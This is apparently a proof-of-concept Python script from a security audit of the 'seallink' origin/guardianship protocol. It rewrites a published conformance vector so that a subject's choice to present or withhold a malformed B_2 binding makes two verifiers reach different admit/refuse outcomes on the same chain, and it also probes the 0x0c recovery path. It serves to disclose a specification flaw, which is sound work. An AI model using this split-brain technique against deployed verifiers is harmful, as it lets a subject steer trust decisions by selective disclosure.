#!/usr/bin/env python3
"""PoC: 0x13 VOLUNTARY_REBIND state is presentation-dependent (contradicts D18-DEC-2 "zero split-brain").

SPEC-04 §6.1 (spec/SPEC-04-origin-and-guardianship.md:235-241) promises that at maturity the origin is
promoted "from on-chain data alone" so that "Every verifier with the same blockchain view agrees 100% on
(active_id, active_seq, active_reg, awaiting_activation) with zero split-brain", yet the same section makes a
*presented* malformed B_2 JSON set `active_binding_invalid = true`, and the purely on-chain inertness filter
for every LATER 0x13 consults `active_binding_invalid` (SPEC-04:229-233; tools/seallink_verifier.py:5844-5886
and 5979-5986).

Starting point: the published, passing vector
  vectors/security-conformance.json :: d13-h1b-repeated-0x13-after-b2-pre-offer-rotation-admit
  (B_1 -> B_2 -> B_3, expected ADMIT_AUTONOMOUS on B_3).
Patch (subject-controlled, all on-chain data stays valid): the subject commits cand_id = object_id(B_2') where
B_2' differs from the honest B_2 only in consent_outpoint.vout (3 instead of the real T_offer consent output 2,
which T_rebind really spends).  The two 0x13 frames are re-encoded with the new commitments and B_3' re-links
supersedes_binding_id to object_id(B_2').  Then the IDENTICAL chain is evaluated twice:
  verifier X: bundle {B_2', B_3'}       verifier Y: bundle {B_3'} (B_2' withheld by the subject)

Usage: python3 poc_0x13_presentation_dependent_chain.py --repo <checkout of 4522c4b>
"""
from __future__ import annotations

import argparse
import copy
import json
import sys

CASE_ID = "d13-h1b-repeated-0x13-after-b2-pre-offer-rotation-admit"


def frame_hex(sl, b: dict) -> str:
    return sl.encode_opreturn(0x13, sl.object_id(b), b2_reg_txid_hex=b["registration"]["txid"],
                              b2_reg_vout=b["registration"]["vout"], delay_blocks=b["delay_blocks"]).hex()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--repo", default=str(__import__("pathlib").Path(__file__).resolve().parents[2]))
    repo = ap.parse_args().repo
    sys.path.insert(0, repo + "/tools")
    import build_security_suite as bss
    import seallink_ref as sl

    doc = json.load(open(repo + "/vectors/security-conformance.json", encoding="utf-8"))
    base = next(c for c in doc["cases"] if c["id"] == CASE_ID)
    print(f"published vector {CASE_ID}: expected={base['expected_verdict']} observed={bss.execute_security_case(copy.deepcopy(base))}")

    b2, b3 = copy.deepcopy(base["inputs"]["origin_bundle"]["voluntary_rebind_bindings"])
    assert b2["seq"] == 2 and b3["seq"] == 3 and b3["supersedes_binding_id"] == sl.object_id(b2)
    chain_s = json.dumps(base["inputs"]["chain"])
    old_f2, old_f3 = frame_hex(sl, b2), frame_hex(sl, b3)

    b2_bad = copy.deepcopy(b2)
    b2_bad["consent_outpoint"]["vout"] = 3          # inconsistent with the on-chain consent spend (vout 2)
    b3_new = copy.deepcopy(b3)
    b3_new["supersedes_binding_id"] = sl.object_id(b2_bad)
    assert chain_s.count(old_f2) == 2 and chain_s.count(old_f3) == 2
    chain_s = chain_s.replace(old_f2, frame_hex(sl, b2_bad)).replace(old_f3, frame_hex(sl, b3_new))

    def run(bundle_bindings: list, label: str, at_height: int | None = None):
        case = copy.deepcopy(base)
        case["id"] = label
        case["inputs"]["chain"] = json.loads(chain_s)
        case["inputs"]["origin_bundle"]["voluntary_rebind_bindings"] = copy.deepcopy(bundle_bindings)
        if at_height is not None:
            case["inputs"]["at_height"] = at_height
        return bss.execute_security_case(case)

    res_x = run([b2_bad, b3_new], "verifier-X")
    res_y = run([b3_new], "verifier-Y")
    print(f"verifier X  same chain, bundle={{B_2', B_3'}}:            {res_x}")
    print(f"verifier Y  same chain, bundle={{B_3'}} (B_2' withheld):   {res_y}")
    # Historical evaluation (e.g. an arbiter re-checking an assent the subject made under B_3 at height 750000):
    hx = run([b2_bad, b3_new], "verifier-X-historical", at_height=750000)
    hy = run([b3_new], "verifier-Y-historical", at_height=750000)
    print(f"historical at_height=750000, bundle={{B_2', B_3'}}:       {hx}")
    print(f"historical at_height=750000, bundle={{B_3'}}:             {hy}")
    # Part 2 - same root cause on the 0x0c recovery line (tools/seallink_verifier.py:5079-5094, 5191-5197):
    rc = next(c for c in doc["cases"] if c["id"] == "d8-r2g01-confirmed-0x0c-invalid-preimage-seq-burns-b1-survives")
    r_with = bss.execute_security_case(copy.deepcopy(rc))
    rc_wo = copy.deepcopy(rc)
    rc_wo["inputs"]["origin_bundle"]["recovery_bindings"] = []
    r_without = bss.execute_security_case(rc_wo)
    print(f"0x0c part: published d8-r2g01 (invalid 0x0c preimage presented): {r_with}; identical chain, preimage withheld: {r_without}")
    split = res_x != res_y and res_y[0].startswith("ADMIT") and res_x[0] == "REFUSE" and r_with != r_without
    print("RESULT: " + (
        f"CONFIRMED identical chain -> Y admits the subject under B_3 ({res_y[0]}) while X refuses {res_x[1]}; "
        "the on-chain 0x13 automaton outcome is chosen by whether the subject discloses its own committed B_2 preimage"
        if split else "NOT CONFIRMED"))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
